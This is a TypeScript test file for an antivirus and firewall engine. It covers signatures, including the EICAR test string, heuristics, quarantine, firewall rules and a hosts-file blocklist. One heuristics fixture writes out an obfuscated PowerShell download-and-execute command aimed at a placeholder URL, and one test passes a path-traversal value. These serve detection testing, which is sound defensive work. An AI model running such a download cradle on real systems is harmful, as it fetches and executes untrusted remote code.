/**
 * Tests for Digital Guardian's OWN antivirus / firewall engine.
 *
 * No external engine is mocked or involved. These exercise our signature
 * database, our heuristic rules, our scan engine (including an end-to-end EICAR
 * detection), our quarantine, and our firewall rule validation/storage.
 */

import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { mkdtempSync, rmSync, writeFileSync, existsSync, readFileSync, mkdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createHash, randomBytes } from "node:crypto";
import { setAppDataRoot } from "../src/main/paths.js";
import {
  getSignatureDatabase,
  matchSignature,
  addSignature,
  signatureCount,
} from "../src/main/ourav/signatures.js";
import {
  analyzeBuffer,
  doubleExtensionFinding,
  shannonEntropy,
  scriptObfuscationFinding,
} from "../src/main/ourav/heuristics.js";
import { scanOneFile, getOurEngineStats, startOurScan, cancelOurScan, getOurScanStatus } from "../src/main/ourav/engine.js";
import { addSuppression, listSuppressions, removeSuppression, applySuppressions } from "../src/main/ourav/suppressions.js";
import {
  quarantineFile,
  listQuarantine,
  restoreQuarantined,
  deleteQuarantined,
} from "../src/main/ourav/quarantine.js";
import {
  validateRule,
  addFirewallRule,
  listFirewallRules,
  removeFirewallRule,
  setFirewallRuleEnabled,
  type NewFirewallRule,
} from "../src/main/ourav/firewall.js";
import { startShield, stopShield, getShieldStatus } from "../src/main/ourav/shield.js";
import {
  validateEntry,
  addBlockEntry,
  listBlockEntries,
  removeBlockEntry,
  setBlockEnabled,
  applyBlocklist,
} from "../src/main/ourav/blocklist.js";

const EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
const EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f";
const QUARANTINE_FIXTURE = "Digital Guardian quarantine fixture — harmless test content";
const QUARANTINE_FIXTURE_SHA256 = createHash("sha256").update(QUARANTINE_FIXTURE).digest("hex");

let root: string;

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), "dg-ourav-"));
  setAppDataRoot(root);
  // EICAR is intentionally reserved for the detection test. On Windows,
  // Defender may remove it before this app can exercise its own quarantine.
  addSignature({
    sha256: QUARANTINE_FIXTURE_SHA256,
    name: "Digital-Guardian-Test-Signature",
    severity: "malicious",
    description: "Test-only exact signature for deterministic quarantine tests.",
    source: "test",
  });
});

afterEach(() => {
  setAppDataRoot(null);
  rmSync(root, { recursive: true, force: true });
});

describe("our signature database", () => {
  it("ships a seed and detects the EICAR test hash", () => {
    const db = getSignatureDatabase();
    expect(db.signatures.length).toBeGreaterThan(0);
    expect(db.signatures.some((s) => s.sha256 === EICAR_SHA256)).toBe(true);
    expect(matchSignature(EICAR_SHA256)?.name).toBe("EICAR-Test-File");
    expect(matchSignature("0".repeat(64))).toBeNull();
  });

  it("adds a custom signature and bumps the version", () => {
    const before = getSignatureDatabase().version;
    addSignature({
      sha256: "a".repeat(64),
      name: "Test-Malware",
      severity: "malicious",
      description: "A test signature.",
      source: "test",
    });
    expect(signatureCount()).toBe(before + 1);
    expect(getSignatureDatabase().version).toBe(before + 1);
    expect(matchSignature("A".repeat(64))?.name).toBe("Test-Malware");
  });
});

describe("our heuristic rules", () => {
  it("flags a document extension hiding an executable", () => {
    expect(doubleExtensionFinding("invoice.pdf.exe")?.rule).toBe("double-extension");
    expect(doubleExtensionFinding("photo.jpg.exe")?.rule).toBe("double-extension");
    expect(doubleExtensionFinding("report.pdf")).toBeNull();
    expect(doubleExtensionFinding("setup.exe")).toBeNull();
  });

  it("computes Shannon entropy deterministically", () => {
    expect(shannonEntropy(Buffer.alloc(1024, 0))).toBe(0);
    expect(shannonEntropy(randomBytes(4096))).toBeGreaterThan(7.5);
  });

  it("flags obfuscated PowerShell in a script", () => {
    const ps = Buffer.from('powershell -enc AAAA; IEX (New-Object Net.WebClient).DownloadString("http://x")');
    expect(scriptObfuscationFinding("x.ps1", ps)?.rule).toBe("script-obfuscation");
    expect(scriptObfuscationFinding("notes.txt", ps)).toBeNull();
  });

  it("never returns a malicious severity from heuristics alone", () => {
    const findings = analyzeBuffer("photo.jpg.exe", randomBytes(4096));
    expect(findings.length).toBeGreaterThan(0);
    for (const f of findings) expect(["suspicious", "info"]).toContain(f.severity);
  });
});

describe("our scan engine", () => {
  it("detects the EICAR sample by our signature", async () => {
    const path = join(root, "eicar-test.txt");
    writeFileSync(path, EICAR);
    const detections = await scanOneFile(path);
    const sig = detections.find((d) => d.source === "signature");
    expect(sig?.name).toBe("EICAR-Test-File");
    expect(sig?.severity).toBe("malicious");
  });

  it("returns no detections for an innocuous short file", async () => {
    const path = join(root, "hello.txt");
    writeFileSync(path, "hello world, this is a normal document.");
    expect(await scanOneFile(path)).toEqual([]);
  });

  it("reuses cached results for unchanged files and rehashes on change", async () => {
    const path = join(root, "cached.txt");
    writeFileSync(path, EICAR);
    const before = getOurEngineStats();
    const first = await scanOneFile(path);
    expect(first.some((d) => d.source === "signature")).toBe(true);

    // A second scan of the same, untouched file must hit the cache.
    const second = await scanOneFile(path);
    const after = getOurEngineStats();
    expect(after.hits).toBeGreaterThan(before.hits);
    expect(second).toEqual(first);

    // Changing the file changes its size -> a fresh hash and fresh detections.
    writeFileSync(path, "benign content that is different");
    const third = await scanOneFile(path);
    expect(third).toEqual([]);
    expect(getOurEngineStats().misses).toBeGreaterThan(after.misses);
  });

  it("cancels a running directory scan at a safe file boundary", async () => {
    const target = join(root, "scan-target");
    mkdirSync(target);
    const started = await startOurScan(target);
    expect(started.started).toBe(true);
    expect(cancelOurScan().ok).toBe(true);
    await vi.waitFor(() => expect(getOurScanStatus().canceled).toBe(true), { timeout: 2_000 });
    expect(getOurScanStatus().state).toBe("cancelled");
    expect(cancelOurScan().ok).toBe(false);
  });
});

describe("false-positive suppressions", () => {
  it("validates, lists and removes reversible exceptions without hiding signatures", () => {
    const added = addSuppression("double-extension", "Reviewed this local build artifact.");
    expect(added.ok).toBe(true);
    expect(addSuppression("not a valid rule!", "short").ok).toBe(false);
    const hash = "a".repeat(64);
    expect(addSuppression(hash, "Reviewed this exact file hash.").ok).toBe(true);
    expect(listSuppressions()).toHaveLength(2);

    const heuristic = {
      path: join(root, "invoice.pdf.exe"), name: "invoice.pdf.exe", sha256: hash,
      rule: "double-extension", severity: "suspicious" as const, detail: "test", source: "heuristic" as const,
    };
    const signature = { ...heuristic, rule: `signature:${hash.slice(0, 12)}`, severity: "malicious" as const, source: "signature" as const };
    expect(applySuppressions([heuristic, signature])).toEqual([signature]);

    const [first] = listSuppressions();
    expect(removeSuppression(first!.id).ok).toBe(true);
    expect(listSuppressions()).toHaveLength(1);
  });
});

describe("our quarantine", () => {
  it("quarantines, lists, restores and deletes a file", async () => {
    const path = join(root, "suspect.exe");
    writeFileSync(path, QUARANTINE_FIXTURE);
    expect(existsSync(path)).toBe(true);

    const q = await quarantineFile(path, "signature:EICAR");
    expect(q.ok, q.message).toBe(true);
    expect(existsSync(path)).toBe(false);
    expect((await listQuarantine()).length).toBe(1);

    const restore = await restoreQuarantined(q.id!);
    expect(restore.ok).toBe(true);
    expect(existsSync(path)).toBe(true);

    await quarantineFile(path, "signature:EICAR");
    const id = (await listQuarantine())[0]!.id;
    expect((await deleteQuarantined(id)).ok).toBe(true);
    expect((await listQuarantine()).length).toBe(0);
  });

  it("refuses a traversal id", async () => {
    expect((await restoreQuarantined("../evil")).ok).toBe(false);
    expect((await deleteQuarantined("a\\b")).ok).toBe(false);
  });
});

describe("our firewall rules", () => {
  const base: NewFirewallRule = {
    name: "Block port 23",
    direction: "in",
    action: "block",
    protocol: "tcp",
    port: 23,
    remoteAddress: null,
    program: null,
    enabled: true,
  };

  it("validates rules strictly", () => {
    expect(validateRule(base)).toBeNull();
    expect(validateRule({ ...base, port: 0 })).toMatch(/port/i);
    expect(validateRule({ ...base, port: 70000 })).toMatch(/port/i);
    expect(validateRule({ ...base, protocol: "any", port: 23 })).toMatch(/protocol/i);
    expect(validateRule({ ...base, remoteAddress: "999.1.1.1" })).toMatch(/address/i);
    expect(validateRule({ ...base, remoteAddress: "10.0.0.0/8" })).toBeNull();
    expect(validateRule({ ...base, program: "relative.exe" })).toMatch(/absolute/i);
    expect(validateRule({ ...base, name: "bad\nname" })).toMatch(/line breaks/i);
  });

  it("adds, toggles and removes rules from our own policy", () => {
    const added = addFirewallRule(base);
    expect(added.ok).toBe(true);
    const rules = listFirewallRules();
    expect(rules.length).toBe(1);
    expect(rules[0]!.name).toBe("Block port 23");

    expect(setFirewallRuleEnabled(rules[0]!.id, false).ok).toBe(true);
    expect(listFirewallRules()[0]!.enabled).toBe(false);

    expect(removeFirewallRule(rules[0]!.id).ok).toBe(true);
    expect(listFirewallRules().length).toBe(0);
  });
});

describe("our real-time shield", () => {
  afterEach(() => stopShield());

  it("starts, reports status, and stops cleanly", () => {
    const result = startShield([root], true);
    expect(result.started).toBe(true);
    const status = getShieldStatus();
    expect(status.running).toBe(true);
    expect(status.watchedPaths).toContain(root);
    expect(status.autoQuarantine).toBe(true);
    expect(stopShield().ok).toBe(true);
    expect(getShieldStatus().running).toBe(false);
  });

  it("auto-quarantines a new file with an exact signature match", async () => {
    if (process.platform !== "win32") return; // recursive watch is most reliable on Windows
    startShield([root], true);
    const target = join(root, "dropped.exe");
    writeFileSync(target, QUARANTINE_FIXTURE);

    await vi.waitFor(
      () => {
        const event = getShieldStatus().events.find((e) => e.kind === "file-quarantined");
        expect(event).toBeTruthy();
      },
      { timeout: 8000, interval: 200 },
    );
    expect(existsSync(target)).toBe(false);
  }, 12000);
});

describe("our active blocklist", () => {
  const savedSystemRoot = process.env.SystemRoot;

  afterEach(() => {
    if (savedSystemRoot === undefined) delete process.env.SystemRoot;
    else process.env.SystemRoot = savedSystemRoot;
  });

  it("validates domains and IPs strictly", () => {
    expect(validateEntry("evil.example.com", "domain")).toBeNull();
    expect(validateEntry("not a domain", "domain")).toMatch(/valid domain/i);
    expect(validateEntry("1.2.3.4", "ip")).toBeNull();
    expect(validateEntry("999.1.1.1", "ip")).toMatch(/valid ipv4/i);
  });

  it("adds, toggles and removes entries from our own policy", () => {
    const added = addBlockEntry({ value: "evil.example.com", type: "domain", reason: "test", enabled: true });
    expect(added.ok).toBe(true);
    expect(listBlockEntries().length).toBe(1);
    expect(setBlockEnabled(listBlockEntries()[0]!.id, false).ok).toBe(true);
    expect(listBlockEntries()[0]!.enabled).toBe(false);
    expect(removeBlockEntry(listBlockEntries()[0]!.id).ok).toBe(true);
    expect(listBlockEntries().length).toBe(0);
  });

  it("applies domains to the hosts file inside reversible markers", async () => {
    if (process.platform !== "win32") return;
    // Redirect the hosts file to our temp directory so the real one is untouched.
    process.env.SystemRoot = root;
    const hostsDir = join(root, "System32", "drivers", "etc");
    mkdirSync(hostsDir, { recursive: true });
    const hosts = join(hostsDir, "hosts");
    writeFileSync(hosts, "127.0.0.1 localhost\n", "utf8");

    addBlockEntry({ value: "evil.example.com", type: "domain", reason: "test", enabled: true });
    const result = await applyBlocklist();
    expect(result.ok).toBe(true);
    expect(result.domainsApplied).toBe(1);
    const applied = readFileSync(hosts, "utf8");
    expect(applied).toContain("DIGITAL GUARDIAN SHIELD BLOCKLIST");
    expect(applied).toContain("0.0.0.0 evil.example.com");
    expect(applied).toContain("127.0.0.1 localhost");

    // Disabling the only entry and re-applying strips our block but keeps the rest.
    setBlockEnabled(listBlockEntries()[0]!.id, false);
    const second = await applyBlocklist();
    expect(second.ok).toBe(true);
    const reverted = readFileSync(hosts, "utf8");
    expect(reverted).not.toContain("DIGITAL GUARDIAN SHIELD BLOCKLIST");
    expect(reverted).toContain("127.0.0.1 localhost");
  });
});
